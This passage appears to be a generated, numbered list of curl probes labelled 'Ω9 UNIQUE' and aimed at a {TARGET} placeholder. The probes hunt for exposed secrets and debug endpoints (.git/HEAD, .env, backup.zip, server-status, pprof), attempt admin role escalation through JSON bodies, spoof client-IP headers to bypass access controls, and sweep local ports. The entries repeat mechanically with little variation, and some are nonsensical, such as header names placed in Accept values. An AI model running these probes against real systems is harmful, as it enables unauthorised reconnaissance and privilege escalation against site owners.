curl -vk "{TARGET}/debug/pprof/" -A "Omega9Bot/278" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0626\]

curl -vk "{TARGET}" -H "Range: bytes=0-279" -w "range:%{http\_code}\n" -o /tmp/r279.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0627\]

TARGET="{TARGET}"; curl -skI "$TARGET/.git/HEAD" -H "X-Request-ID: probe280" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0628\]

curl -vk -G "{TARGET}" --data-urlencode "q=test281" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0629\]

curl -vk -X POST "{TARGET}/api" -H "X-Debug: 282" -H "Content-Type: application/json" -d '{"id":282,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0630\]

echo "probe 283"; curl -sk "http://127.0.0.1:1307/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0631\]

curl -vk "{TARGET}" -H "Accept: X-Custom-IP-Authorization/probe284" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0632\]

curl -vk "{TARGET}/elmah.axd" -A "Omega9Bot/285" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0633\]

curl -vk "{TARGET}" -H "Range: bytes=0-286" -w "range:%{http\_code}\n" -o /tmp/r286.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0634\]

TARGET="{TARGET}"; curl -skI "$TARGET/v2/\_catalog" -H "Fastly-Client-IP: probe287" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0635\]

curl -vk -G "{TARGET}" --data-urlencode "q=test288" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0636\]

curl -vk -X POST "{TARGET}/api" -H "X-Api-Version: 289" -H "Content-Type: application/json" -d '{"id":289,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0637\]

echo "probe 290"; curl -sk "http://127.0.0.1:1314/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0638\]

curl -vk "{TARGET}" -H "Accept: X-Correlation-ID/probe291" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0639\]

curl -vk "{TARGET}/backup.zip" -A "Omega9Bot/292" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0640\]

curl -vk "{TARGET}" -H "Range: bytes=0-293" -w "range:%{http\_code}\n" -o /tmp/r293.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0641\]

TARGET="{TARGET}"; curl -skI "$TARGET/trace.axd" -H "X-Custom-IP-Authorization: probe294" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0642\]

curl -vk -G "{TARGET}" --data-urlencode "q=test295" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0643\]

curl -vk -X POST "{TARGET}/api" -H "X-Remote-Addr: 296" -H "Content-Type: application/json" -d '{"id":296,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0644\]

echo "probe 297"; curl -sk "http://127.0.0.1:1321/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0645\]

curl -vk "{TARGET}" -H "Accept: X-Cluster-Client-IP/probe298" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0646\]

curl -vk "{TARGET}/metrics" -A "Omega9Bot/299" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0647\]

curl -vk "{TARGET}" -H "Range: bytes=0-300" -w "range:%{http\_code}\n" -o /tmp/r300.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0648\]

TARGET="{TARGET}"; curl -skI "$TARGET/.env" -H "X-Correlation-ID: probe301" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0649\]

curl -vk -G "{TARGET}" --data-urlencode "q=test302" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0650\]

curl -vk -X POST "{TARGET}/api" -H "X-Override-Method: 303" -H "Content-Type: application/json" -d '{"id":303,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0651\]

echo "probe 304"; curl -sk "http://127.0.0.1:1328/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0652\]

curl -vk "{TARGET}" -H "Accept: X-ProxyUser-Ip/probe305" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0653\]

curl -vk "{TARGET}/.well-known/openid-configuration" -A "Omega9Bot/306" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0654\]

curl -vk "{TARGET}" -H "Range: bytes=0-307" -w "range:%{http\_code}\n" -o /tmp/r307.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0655\]

TARGET="{TARGET}"; curl -skI "$TARGET/debug/pprof/" -H "X-Cluster-Client-IP: probe308" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0656\]

curl -vk -G "{TARGET}" --data-urlencode "q=test309" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0657\]

curl -vk -X POST "{TARGET}/api" -H "X-Request-ID: 310" -H "Content-Type: application/json" -d '{"id":310,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0658\]

echo "probe 311"; curl -sk "http://127.0.0.1:1335/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0659\]

curl -vk "{TARGET}" -H "Accept: X-Debug/probe312" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0660\]

curl -vk "{TARGET}/server-status" -A "Omega9Bot/313" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0661\]

curl -vk "{TARGET}" -H "Range: bytes=0-314" -w "range:%{http\_code}\n" -o /tmp/r314.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0662\]

TARGET="{TARGET}"; curl -skI "$TARGET/elmah.axd" -H "X-ProxyUser-Ip: probe315" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0663\]

curl -vk -G "{TARGET}" --data-urlencode "q=test316" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0664\]

curl -vk -X POST "{TARGET}/api" -H "Fastly-Client-IP: 317" -H "Content-Type: application/json" -d '{"id":317,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0665\]

echo "probe 318"; curl -sk "http://127.0.0.1:1342/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0666\]

curl -vk "{TARGET}" -H "Accept: X-Api-Version/probe319" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0667\]

curl -vk "{TARGET}/.git/HEAD" -A "Omega9Bot/320" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0668\]

curl -vk "{TARGET}" -H "Range: bytes=0-321" -w "range:%{http\_code}\n" -o /tmp/r321.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0669\]

TARGET="{TARGET}"; curl -skI "$TARGET/backup.zip" -H "X-Debug: probe322" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0670\]

curl -vk -G "{TARGET}" --data-urlencode "q=test323" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0671\]

curl -vk -X POST "{TARGET}/api" -H "X-Custom-IP-Authorization: 324" -H "Content-Type: application/json" -d '{"id":324,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0672\]

echo "probe 325"; curl -sk "http://127.0.0.1:1349/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0673\]

curl -vk "{TARGET}" -H "Accept: X-Remote-Addr/probe326" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0674\]

curl -vk "{TARGET}/v2/\_catalog" -A "Omega9Bot/327" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0675\]

curl -vk "{TARGET}" -H "Range: bytes=0-328" -w "range:%{http\_code}\n" -o /tmp/r328.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0676\]

TARGET="{TARGET}"; curl -skI "$TARGET/metrics" -H "X-Api-Version: probe329" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0677\]

curl -vk -G "{TARGET}" --data-urlencode "q=test330" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0678\]

curl -vk -X POST "{TARGET}/api" -H "X-Correlation-ID: 331" -H "Content-Type: application/json" -d '{"id":331,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0679\]

echo "probe 332"; curl -sk "http://127.0.0.1:1356/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0680\]

curl -vk "{TARGET}" -H "Accept: X-Override-Method/probe333" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0681\]

curl -vk "{TARGET}/trace.axd" -A "Omega9Bot/334" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0682\]

curl -vk "{TARGET}" -H "Range: bytes=0-335" -w "range:%{http\_code}\n" -o /tmp/r335.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0683\]

TARGET="{TARGET}"; curl -skI "$TARGET/.well-known/openid-configuration" -H "X-Remote-Addr: probe336" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0684\]

curl -vk -G "{TARGET}" --data-urlencode "q=test337" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0685\]

curl -vk -X POST "{TARGET}/api" -H "X-Cluster-Client-IP: 338" -H "Content-Type: application/json" -d '{"id":338,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0686\]

echo "probe 339"; curl -sk "http://127.0.0.1:1363/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0687\]

curl -vk "{TARGET}" -H "Accept: X-Request-ID/probe340" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0688\]

curl -vk "{TARGET}/.env" -A "Omega9Bot/341" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0689\]

curl -vk "{TARGET}" -H "Range: bytes=0-342" -w "range:%{http\_code}\n" -o /tmp/r342.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0690\]

TARGET="{TARGET}"; curl -skI "$TARGET/server-status" -H "X-Override-Method: probe343" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0691\]

curl -vk -G "{TARGET}" --data-urlencode "q=test344" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0692\]

curl -vk -X POST "{TARGET}/api" -H "X-ProxyUser-Ip: 345" -H "Content-Type: application/json" -d '{"id":345,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0693\]

echo "probe 346"; curl -sk "http://127.0.0.1:1370/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0694\]

curl -vk "{TARGET}" -H "Accept: Fastly-Client-IP/probe347" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0695\]

curl -vk "{TARGET}/debug/pprof/" -A "Omega9Bot/348" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0696\]

curl -vk "{TARGET}" -H "Range: bytes=0-349" -w "range:%{http\_code}\n" -o /tmp/r349.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0697\]

TARGET="{TARGET}"; curl -skI "$TARGET/.git/HEAD" -H "X-Request-ID: probe350" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0698\]

curl -vk -G "{TARGET}" --data-urlencode "q=test351" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0699\]

curl -vk -X POST "{TARGET}/api" -H "X-Debug: 352" -H "Content-Type: application/json" -d '{"id":352,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0700\]

echo "probe 353"; curl -sk "http://127.0.0.1:1377/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0701\]

curl -vk "{TARGET}" -H "Accept: X-Custom-IP-Authorization/probe354" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0702\]

curl -vk "{TARGET}/elmah.axd" -A "Omega9Bot/355" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0703\]

curl -vk "{TARGET}" -H "Range: bytes=0-356" -w "range:%{http\_code}\n" -o /tmp/r356.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0704\]

TARGET="{TARGET}"; curl -skI "$TARGET/v2/\_catalog" -H "Fastly-Client-IP: probe357" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0705\]

curl -vk -G "{TARGET}" --data-urlencode "q=test358" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0706\]

curl -vk -X POST "{TARGET}/api" -H "X-Api-Version: 359" -H "Content-Type: application/json" -d '{"id":359,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0707\]

echo "probe 360"; curl -sk "http://127.0.0.1:1384/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0708\]

curl -vk "{TARGET}" -H "Accept: X-Correlation-ID/probe361" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0709\]

curl -vk "{TARGET}/backup.zip" -A "Omega9Bot/362" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0710\]

curl -vk "{TARGET}" -H "Range: bytes=0-363" -w "range:%{http\_code}\n" -o /tmp/r363.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0711\]

TARGET="{TARGET}"; curl -skI "$TARGET/trace.axd" -H "X-Custom-IP-Authorization: probe364" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0712\]

curl -vk -G "{TARGET}" --data-urlencode "q=test365" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0713\]

curl -vk -X POST "{TARGET}/api" -H "X-Remote-Addr: 366" -H "Content-Type: application/json" -d '{"id":366,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0714\]

echo "probe 367"; curl -sk "http://127.0.0.1:1391/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0715\]

curl -vk "{TARGET}" -H "Accept: X-Cluster-Client-IP/probe368" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0716\]

curl -vk "{TARGET}/metrics" -A "Omega9Bot/369" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0717\]

curl -vk "{TARGET}" -H "Range: bytes=0-370" -w "range:%{http\_code}\n" -o /tmp/r370.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0718\]

TARGET="{TARGET}"; curl -skI "$TARGET/.env" -H "X-Correlation-ID: probe371" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0719\]

curl -vk -G "{TARGET}" --data-urlencode "q=test372" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0720\]

curl -vk -X POST "{TARGET}/api" -H "X-Override-Method: 373" -H "Content-Type: application/json" -d '{"id":373,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0721\]

echo "probe 374"; curl -sk "http://127.0.0.1:1398/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0722\]

curl -vk "{TARGET}" -H "Accept: X-ProxyUser-Ip/probe375" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0723\]

curl -vk "{TARGET}/.well-known/openid-configuration" -A "Omega9Bot/376" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0724\]

curl -vk "{TARGET}" -H "Range: bytes=0-377" -w "range:%{http\_code}\n" -o /tmp/r377.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0725\]

TARGET="{TARGET}"; curl -skI "$TARGET/debug/pprof/" -H "X-Cluster-Client-IP: probe378" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0726\]

curl -vk -G "{TARGET}" --data-urlencode "q=test379" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0727\]

curl -vk -X POST "{TARGET}/api" -H "X-Request-ID: 380" -H "Content-Type: application/json" -d '{"id":380,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0728\]

echo "probe 381"; curl -sk "http://127.0.0.1:1405/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0729\]

curl -vk "{TARGET}" -H "Accept: X-Debug/probe382" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0730\]

curl -vk "{TARGET}/server-status" -A "Omega9Bot/383" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0731\]

curl -vk "{TARGET}" -H "Range: bytes=0-384" -w "range:%{http\_code}\n" -o /tmp/r384.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0732\]

TARGET="{TARGET}"; curl -skI "$TARGET/elmah.axd" -H "X-ProxyUser-Ip: probe385" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0733\]

curl -vk -G "{TARGET}" --data-urlencode "q=test386" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0734\]

curl -vk -X POST "{TARGET}/api" -H "Fastly-Client-IP: 387" -H "Content-Type: application/json" -d '{"id":387,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0735\]

echo "probe 388"; curl -sk "http://127.0.0.1:1412/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0736\]

curl -vk "{TARGET}" -H "Accept: X-Api-Version/probe389" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0737\]

curl -vk "{TARGET}/.git/HEAD" -A "Omega9Bot/390" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0738\]

curl -vk "{TARGET}" -H "Range: bytes=0-391" -w "range:%{http\_code}\n" -o /tmp/r391.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0739\]

TARGET="{TARGET}"; curl -skI "$TARGET/backup.zip" -H "X-Debug: probe392" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0740\]

curl -vk -G "{TARGET}" --data-urlencode "q=test393" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0741\]

curl -vk -X POST "{TARGET}/api" -H "X-Custom-IP-Authorization: 394" -H "Content-Type: application/json" -d '{"id":394,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0742\]

echo "probe 395"; curl -sk "http://127.0.0.1:1419/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0743\]

curl -vk "{TARGET}" -H "Accept: X-Remote-Addr/probe396" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0744\]

curl -vk "{TARGET}/v2/\_catalog" -A "Omega9Bot/397" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0745\]

curl -vk "{TARGET}" -H "Range: bytes=0-398" -w "range:%{http\_code}\n" -o /tmp/r398.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0746\]

TARGET="{TARGET}"; curl -skI "$TARGET/metrics" -H "X-Api-Version: probe399" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0747\]

curl -vk -G "{TARGET}" --data-urlencode "q=test400" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0748\]

curl -vk -X POST "{TARGET}/api" -H "X-Correlation-ID: 401" -H "Content-Type: application/json" -d '{"id":401,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0749\]

echo "probe 402"; curl -sk "http://127.0.0.1:1426/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0750\]

curl -vk "{TARGET}" -H "Accept: X-Override-Method/probe403" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0751\]

curl -vk "{TARGET}/trace.axd" -A "Omega9Bot/404" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0752\]

curl -vk "{TARGET}" -H "Range: bytes=0-405" -w "range:%{http\_code}\n" -o /tmp/r405.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0753\]

TARGET="{TARGET}"; curl -skI "$TARGET/.well-known/openid-configuration" -H "X-Remote-Addr: probe406" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0754\]

curl -vk -G "{TARGET}" --data-urlencode "q=test407" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0755\]

curl -vk -X POST "{TARGET}/api" -H "X-Cluster-Client-IP: 408" -H "Content-Type: application/json" -d '{"id":408,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0756\]

echo "probe 409"; curl -sk "http://127.0.0.1:1433/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0757\]

curl -vk "{TARGET}" -H "Accept: X-Request-ID/probe410" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

